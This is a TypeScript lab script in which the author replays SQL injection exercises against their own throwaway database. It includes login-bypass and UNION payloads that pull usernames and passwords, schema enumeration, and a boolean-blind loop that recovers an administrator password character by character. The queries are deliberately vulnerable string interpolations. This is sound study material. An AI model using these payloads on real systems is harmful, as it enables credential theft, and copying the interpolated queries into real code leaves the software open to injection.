// My own small copy of the queries in labs 1-8, on my own throwaway database.
// It runs every payload and prints what the database does with it.
// Run it with: npm run labs
import { pool } from "../src/db.ts";

const show = async (label: string, sql: string) => {
  try {
    const { rows } = await pool.query(sql);
    console.log(`  ${label}\n    -> ${rows.length} rows ${JSON.stringify(rows).slice(0, 330)}`);
  } catch (error) {
    console.log(`  ${label}\n    -> ERROR: ${(error as Error).message}`);
  }
};

type Lab = { title: string; query: (input: string) => string; payloads: string[] };

const labs: Lab[] = [
  {
    title: "Lab 1: hidden data",
    query: (c) => `SELECT name, released FROM products WHERE category = '${c}' AND released = 1`,
    payloads: ["Gifts", "'", "Gifts'--", "' OR 1=1--"],
  },
  {
    title: "Lab 2: login bypass (blank password)",
    query: (u) => `SELECT username FROM users WHERE username = '${u}' AND password = ''`,
    payloads: ["administrator", "administrator'--"],
  },
  {
    title: "Lab 3: UNION with two text columns",
    query: (c) => `SELECT name, description FROM products WHERE category = '${c}'`,
    payloads: [
      "' ORDER BY 2--",
      "' ORDER BY 3--",
      "' UNION SELECT 'abc', 'def'--",
      "' UNION SELECT username, password FROM users--",
    ],
  },
  {
    title: "Lab 4: number of columns",
    query: (c) => `SELECT id, name, price FROM products WHERE category = '${c}'`,
    payloads: [
      "' ORDER BY 3--",
      "' ORDER BY 4--",
      "' UNION SELECT NULL--",
      "' UNION SELECT NULL, NULL--",
      "' UNION SELECT NULL, NULL, NULL--",
    ],
  },
  {
    title: "Lab 5: which column takes text",
    query: (c) => `SELECT id, name, price FROM products WHERE category = '${c}'`,
    payloads: [
      "' UNION SELECT 'a', NULL, NULL--",
      "' UNION SELECT NULL, 'a', NULL--",
      "' UNION SELECT NULL, NULL, 'a'--",
      "' UNION SELECT username, NULL, NULL FROM users--",
    ],
  },
  {
    title: "Lab 6: two values in one column",
    query: (c) => `SELECT id, name FROM products WHERE category = '${c}'`,
    payloads: [
      "' UNION SELECT username, password FROM users--",
      "' UNION SELECT NULL, username || '~' || password FROM users--",
    ],
  },
  {
    title: "Lab 7: examine the database",
    query: (c) => `SELECT name, description FROM products WHERE category = '${c}'`,
    payloads: [
      "' UNION SELECT @@version, NULL--",
      "' UNION SELECT version(), NULL--",
      "' UNION SELECT table_name, NULL FROM information_schema.tables WHERE table_schema = 'public'--",
      "' UNION SELECT column_name, data_type FROM information_schema.columns WHERE table_name = 'users_qzkfwd'--",
      "' UNION SELECT username_hmvxra, password_tbnloe FROM users_qzkfwd--",
    ],
  },
];

for (const lab of labs) {
  console.log(`\n${lab.title}`);
  for (const payload of lab.payloads) await show(payload, lab.query(payload));
}

// Lab 8: the page only says "Welcome back" when the query finds a row.
console.log("\nLab 8: blind");
let questions = 0;
const welcomeBack = async (cookie: string) => {
  questions++;
  const { rows } = await pool.query(
    `SELECT tracking_id FROM tracking WHERE tracking_id = '${cookie}'`,
  );
  return rows.length > 0;
};
const password = "(SELECT password FROM users WHERE username = 'administrator')";

console.log("  xyz' AND 1=1--  ->", (await welcomeBack("xyz' AND 1=1--")) ? "Welcome back" : "nothing");
console.log("  xyz' AND 1=2--  ->", (await welcomeBack("xyz' AND 1=2--")) ? "Welcome back" : "nothing");

questions = 0;
let length = 1;
while (await welcomeBack(`xyz' AND LENGTH(${password}) > ${length}--`)) length++;
console.log(`  length of the password: ${length} (${questions} questions)`);

questions = 0;
let found = "";
for (let position = 1; position <= length; position++) {
  for (const letter of "abcdefghijklmnopqrstuvwxyz0123456789") {
    if (await welcomeBack(`xyz' AND SUBSTRING(${password}, ${position}, 1) = '${letter}'--`)) {
      found += letter;
      break;
    }
  }
}
console.log(`  password: ${found} (${questions} questions)`);

await pool.end();
